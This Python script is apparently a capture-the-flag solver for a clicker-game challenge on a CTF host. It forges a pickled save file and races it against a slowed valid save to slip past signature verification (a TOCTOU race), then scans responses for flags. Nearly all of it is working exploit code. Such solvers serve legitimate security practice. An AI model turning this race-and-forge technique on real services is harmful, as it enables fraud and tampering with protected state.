#!/usr/bin/env python3
import argparse
import base64
import concurrent.futures
import datetime as dt
import hashlib
import html
import http.cookiejar
import json
import os
import pickle
from pathlib import Path
import re
import threading
import time
import urllib.error
import urllib.parse
import urllib.request


HERE = Path(__file__).resolve().parent
CHALLENGE_DIR = HERE.parents[1]
INSTANCER_BASE = "http://chal3.teagod.tech:8001/"
FLAG_RE = re.compile(r"NHNC\{[^}\r\n]{0,200}\}")
URL_RE = re.compile(r"https?://[A-Za-z0-9_.:-]+/?")


def stamp():
    return dt.datetime.utcnow().strftime("%Y%m%d-%H%M%S")


def compact(data, limit=800):
    if isinstance(data, bytes):
        data = data.decode("utf-8", "replace")
    return str(data)[:limit].replace("\r", "\\r").replace("\n", "\\n")


def find_token():
    if os.environ.get("NHNC_TOKEN", "").strip():
        return os.environ["NHNC_TOKEN"].strip(), "env"
    for parent in [HERE, *HERE.parents]:
        p = parent / ".token"
        try:
            val = p.read_text(encoding="utf-8").strip()
        except OSError:
            continue
        if val:
            return val, str(p)
    return "", ""


def find_flags(obj):
    text = obj if isinstance(obj, str) else json.dumps(obj, ensure_ascii=False, default=str)
    return sorted(set(x for x in FLAG_RE.findall(text) if x != "NHNC{...}"))


def extract_urls_from_text(text):
    out = set()
    for u in URL_RE.findall(text):
        if "chal3.teagod.tech" in u:
            out.add(u.rstrip("/") + "/")
    for h in re.findall(r"\b[A-Fa-f0-9]{32}\.chal3\.teagod\.tech(?::8001)?\b", text):
        if ":" not in h:
            h += ":8001"
        out.add("http://" + h.rstrip("/") + "/")
    return out


def candidate_bases(extra):
    bases = set()
    bases.add(INSTANCER_BASE)
    for item in extra:
        if item:
            bases.add(item.rstrip("/") + "/")
    for path in [
        CHALLENGE_DIR / "README.md",
        CHALLENGE_DIR / "solve" / "INBOX.md",
        HERE / "findings.md",
    ]:
        try:
            bases.update(extract_urls_from_text(path.read_text(encoding="utf-8", errors="replace")))
        except OSError:
            pass
    return sorted(bases)


class Client:
    def __init__(self, base, trace_path, name="client", timeout=8):
        self.base = base.rstrip("/") + "/"
        self.name = name
        self.timeout = timeout
        self.trace_path = Path(trace_path)
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.jar))
        self.action_token = ""

    def url(self, path):
        return urllib.parse.urljoin(self.base, path.lstrip("/"))

    def record(self, entry):
        entry["ts"] = dt.datetime.utcnow().replace(microsecond=0).isoformat() + "Z"
        entry["client"] = self.name
        entry["base"] = self.base
        if "headers" in entry and entry["headers"].get("X-Action-Token"):
            entry["headers"] = dict(entry["headers"])
            entry["headers"]["X-Action-Token"] = "<redacted:%d chars>" % len(self.action_token)
        with self.trace_path.open("a", encoding="utf-8") as f:
            f.write(json.dumps(entry, ensure_ascii=True, sort_keys=True) + "\n")

    def request(self, method, path, body=None, headers=None, label="request"):
        headers = dict(headers or {})
        headers.setdefault("User-Agent", "codex-load-verify-race/1.0")
        headers.setdefault("Accept", "application/json")
        if method != "GET" and self.action_token and "X-Action-Token" not in headers:
            headers["X-Action-Token"] = self.action_token
        req = urllib.request.Request(self.url(path), method=method, data=body, headers=headers)
        status = 0
        resp_headers = {}
        raw = b""
        err = ""
        try:
            with self.opener.open(req, timeout=self.timeout) as resp:
                status = resp.status
                resp_headers = dict(resp.headers.items())
                raw = resp.read(2000000)
        except urllib.error.HTTPError as exc:
            status = exc.code
            resp_headers = dict(exc.headers.items())
            raw = exc.read(2000000)
            err = "HTTPError:%d" % exc.code
        except Exception as exc:
            err = "%s:%s" % (type(exc).__name__, exc)
        obj = None
        if raw[:1] in (b"{", b"[") or "json" in resp_headers.get("Content-Type", ""):
            try:
                obj = json.loads(raw.decode("utf-8"))
            except Exception:
                obj = None
        if isinstance(obj, dict) and obj.get("actionToken"):
            self.action_token = str(obj["actionToken"])
        rec = {
            "label": label,
            "method": method,
            "path": path,
            "status": status,
            "error": err,
            "content_type": resp_headers.get("Content-Type", ""),
            "body_len": len(raw),
            "preview": compact(raw),
            "json_summary": summarize_state(obj),
            "flags": find_flags(obj or raw.decode("utf-8", "replace")),
            "headers": headers,
        }
        self.record(rec)
        return status, resp_headers, raw, obj, err

    def get_state(self, label="state"):
        return self.request("GET", "/api/state", label=label)

    def save(self, label="save"):
        return self.request("POST", "/api/save", headers={"Accept": "application/octet-stream"}, label=label)

    def load(self, body, label="load"):
        return self.request("POST", "/api/load", body=body, headers={"Content-Type": "application/octet-stream", "Accept": "application/json"}, label=label)


def summarize_state(obj):
    if not isinstance(obj, dict):
        return None
    state = obj.get("state") if isinstance(obj.get("state"), dict) else obj
    return {
        "error": obj.get("error"),
        "message": obj.get("message"),
        "actionToken_len": len(str(obj.get("actionToken") or "")),
        "cucumbers": state.get("cucumbers") if isinstance(state, dict) else None,
        "totalHarvested": state.get("totalHarvested") if isinstance(state, dict) else None,
        "redeemedCodes": sorted((state.get("redeemedCodes") or {}).keys())[:8] if isinstance(state, dict) and isinstance(state.get("redeemedCodes"), dict) else None,
        "flags": find_flags(obj),
    }


def parse_create_form(body):
    text = body.decode("utf-8", "replace")
    action = "/create"
    m = re.search(r"<form[^>]+action=['\"]([^'\"]+)['\"]", text, re.I)
    if m:
        action = html.unescape(m.group(1))
    fields = {}
    for name in re.findall(r"<input[^>]+name=['\"]([^'\"]+)['\"][^>]*>", text, re.I):
        fields[html.unescape(name)] = ""
    for m in re.finditer(r"<input[^>]+>", text, re.I):
        tag = m.group(0)
        nm = re.search(r"name=['\"]([^'\"]+)['\"]", tag, re.I)
        if not nm:
            continue
        val = re.search(r"value=['\"]([^'\"]*)['\"]", tag, re.I)
        fields[html.unescape(nm.group(1))] = html.unescape(val.group(1) if val else "")
    return action, fields


def attempt_instancer_create(outdir):
    token, source = find_token()
    rec = {"token_source": source, "token": "<redacted:%d chars>" % len(token) if token else "", "candidate_urls": []}
    if not token:
        rec["error"] = "no-token"
        return rec
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    try:
        root_req = urllib.request.Request(INSTANCER_BASE, headers={"User-Agent": "codex-load-race-instancer/1.0"})
        with opener.open(root_req, timeout=10) as resp:
            root = resp.read(200000)
        action, fields = parse_create_form(root)
        fields["token"] = token
        data = urllib.parse.urlencode(fields).encode()
        req = urllib.request.Request(urllib.parse.urljoin(INSTANCER_BASE, action), method="POST", data=data, headers={"User-Agent": "codex-load-race-instancer/1.0", "Content-Type": "application/x-www-form-urlencoded", "Accept": "application/json,text/html,*/*"})
        try:
            with opener.open(req, timeout=20) as resp:
                raw = resp.read(200000)
                status = resp.status
                headers = dict(resp.headers.items())
        except urllib.error.HTTPError as exc:
            raw = exc.read(200000)
            status = exc.code
            headers = dict(exc.headers.items())
        text = raw.decode("utf-8", "replace")
        rec.update({"status": status, "headers": {k: v for k, v in headers.items() if k.lower() not in ("set-cookie",)}, "preview": compact(text), "candidate_urls": sorted(extract_urls_from_text(text))})
    except Exception as exc:
        rec["error"] = repr(exc)
    (outdir / "instancer_create.json").write_text(json.dumps(rec, indent=2, ensure_ascii=True), encoding="utf-8")
    return rec


def valid_game_base(base, trace_path):
    c = Client(base, trace_path, "validate", timeout=6)
    status, headers, raw, obj, err = c.get_state("validate-state")
    return status == 200 and isinstance(obj, dict) and ("state" in obj or "actionToken" in obj)


def decode_save(save_body):
    inner = bytes.fromhex(save_body.decode("ascii", "strict"))
    if len(inner) < 80:
        raise ValueError("save inner too short")
    digest = inner[-64:]
    b64 = inner[:-64]
    pickle_bytes = base64.b64decode(b64, validate=False)
    return b64, digest, pickle_bytes


def build_forged(digest, nonce):
    forged = {
        "cucumbers": 10**21,
        "totalHarvested": 10**21,
        "totalClicks": 777,
        "startedAt": 0.0,
        "lastUpdate": 0.0,
        "owned": {},
        "badges": {},
        "consumables": {},
        "redeemedCodes": {"CODEX_RACE_NONCE": nonce},
        "achievements": {},
        "fatigue": 0,
        "lastFatigueUpdate": 0.0,
        "lastClickAt": 0.0,
        "activeEvents": [],
        "eventCooldowns": {},
        "nextEventRoll": 0.0,
    }
    p = pickle.dumps(forged, protocol=5)
    return base64.b64encode(p) + digest


def build_valid_slow(b64, digest, junk_size):
    return b64 + (b"!" * junk_size) + digest


def has_nonce(obj, nonce):
    if obj is None:
        return False
    blob = json.dumps(obj, ensure_ascii=False, default=str)
    return nonce in blob or "CODEX_RACE_NONCE" in blob or "1e+21" in blob or "1000000000000000000000" in blob


def run_race(base, outdir, rounds, forged_per_round, junk_size, nonce):
    trace_path = outdir / "http_trace.jsonl"
    clients = [Client(base, trace_path, "c%d" % i, timeout=12) for i in range(max(2, forged_per_round + 1))]
    for c in clients:
        c.get_state("warm-state")
    status, headers, save_body, obj, err = clients[0].save("initial-save")
    if status != 200 or not save_body:
        return {"error": "save-failed", "status": status, "preview": compact(save_body), "http_error": err}
    b64, digest, raw_pickle = decode_save(save_body)
    valid_slow_inner = build_valid_slow(b64, digest, junk_size)
    forged_inner = build_forged(digest, nonce)
    valid_slow = valid_slow_inner.hex().encode("ascii")
    forged = forged_inner.hex().encode("ascii")
    (outdir / "valid_slow.bak").write_bytes(valid_slow)
    (outdir / "forged_sentinel.bak").write_bytes(forged)
    prep = {
        "valid_save_len": len(save_body),
        "valid_pickle_sha256": hashlib.sha256(raw_pickle).hexdigest(),
        "digest": digest.decode("ascii", "replace"),
        "valid_slow_len": len(valid_slow),
        "forged_len": len(forged),
        "nonce": nonce,
        "junk_size": junk_size,
    }
    (outdir / "payload_prep.json").write_text(json.dumps(prep, indent=2, ensure_ascii=True), encoding="utf-8")

    # Prove the slow valid payload still loads before racing; otherwise the race shape is invalid.
    v_status, v_headers, v_raw, v_obj, v_err = clients[0].load(valid_slow, "precheck-valid-slow")
    f_status, f_headers, f_raw, f_obj, f_err = clients[1].load(forged, "precheck-forged")
    precheck = {
        "valid_slow_status": v_status,
        "valid_slow_summary": summarize_state(v_obj),
        "valid_slow_error": v_err,
        "forged_status": f_status,
        "forged_summary": summarize_state(f_obj),
        "forged_error": f_err,
        "forged_nonce_hit": has_nonce(f_obj, nonce),
    }
    (outdir / "precheck.json").write_text(json.dumps(precheck, indent=2, ensure_ascii=True), encoding="utf-8")
    if has_nonce(f_obj, nonce):
        return {"candidate": "precheck-forged-loaded", "precheck": precheck, "flags": find_flags(f_obj)}

    hits = []
    statuses = {}
    for rnd in range(rounds):
        barrier = threading.Barrier(forged_per_round + 1)

        def send_valid():
            barrier.wait()
            return ("valid", clients[0].load(valid_slow, "race-%04d-valid-slow" % rnd))

        def send_forged(i):
            barrier.wait()
            c = clients[(i % (len(clients) - 1)) + 1]
            return ("forged-%d" % i, c.load(forged, "race-%04d-forged-%02d" % (rnd, i)))

        with concurrent.futures.ThreadPoolExecutor(max_workers=forged_per_round + 1) as ex:
            futs = [ex.submit(send_valid)]
            futs.extend(ex.submit(send_forged, i) for i in range(forged_per_round))
            for fut in concurrent.futures.as_completed(futs):
                label, resp = fut.result()
                status, h, raw, obj, err = resp
                statuses[str(status)] = statuses.get(str(status), 0) + 1
                flags = find_flags(obj or raw.decode("utf-8", "replace"))
                if flags or (label.startswith("forged") and has_nonce(obj, nonce)):
                    hit = {
                        "round": rnd,
                        "label": label,
                        "status": status,
                        "summary": summarize_state(obj),
                        "flags": flags,
                        "preview": compact(raw, 2000),
                    }
                    hits.append(hit)
                    (outdir / "hit.json").write_text(json.dumps(hit, indent=2, ensure_ascii=True), encoding="utf-8")
                    return {"candidate": "race-hit", "hit": hit, "flags": flags, "statuses": statuses}
        if rnd and rnd % 10 == 0:
            time.sleep(0.05)
    return {"candidate": "", "hits": hits, "statuses": statuses, "precheck": precheck}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", action="append", default=[])
    ap.add_argument("--rounds", type=int, default=80)
    ap.add_argument("--forged-per-round", type=int, default=4)
    ap.add_argument("--junk-size", type=int, default=262144)
    ap.add_argument("--nonce", default="CDX06_LOAD_RACE_" + stamp())
    args = ap.parse_args()

    outdir = HERE / "load-verify-race-probe" / stamp()
    outdir.mkdir(parents=True, exist_ok=True)
    trace_path = outdir / "http_trace.jsonl"

    bases = candidate_bases(args.base)
    inst = attempt_instancer_create(outdir)
    bases.extend(inst.get("candidate_urls") or [])
    bases = sorted(set(bases))
    live = []
    validations = []
    for base in bases:
        ok = valid_game_base(base, trace_path)
        validations.append({"base": base, "live": ok})
        if ok:
            live.append(base)
    summary = {
        "outdir": str(outdir),
        "angle": "valid-signed-load vs forged-load TOCTOU verifier-state race",
        "nonce": args.nonce,
        "bases": bases,
        "validations": validations,
        "instancer": inst,
        "live_bases": live,
        "flags": [],
    }
    if live:
        result = run_race(live[0], outdir, args.rounds, args.forged_per_round, args.junk_size, args.nonce)
        summary["race_result"] = result
        summary["flags"] = sorted(set(result.get("flags") or []))
    else:
        summary["race_result"] = {"error": "no-live-game-host"}
    summary_path = outdir / "summary.json"
    summary_path.write_text(json.dumps(summary, indent=2, ensure_ascii=True), encoding="utf-8")
    print(json.dumps({"summary": str(summary_path), "live_bases": live, "flag_count": len(summary["flags"]), "race_candidate": summary["race_result"].get("candidate")}, indent=2))
    for flag in summary["flags"]:
        print(flag)
    return 2 if summary["flags"] else 0


if __name__ == "__main__":
    raise SystemExit(main())
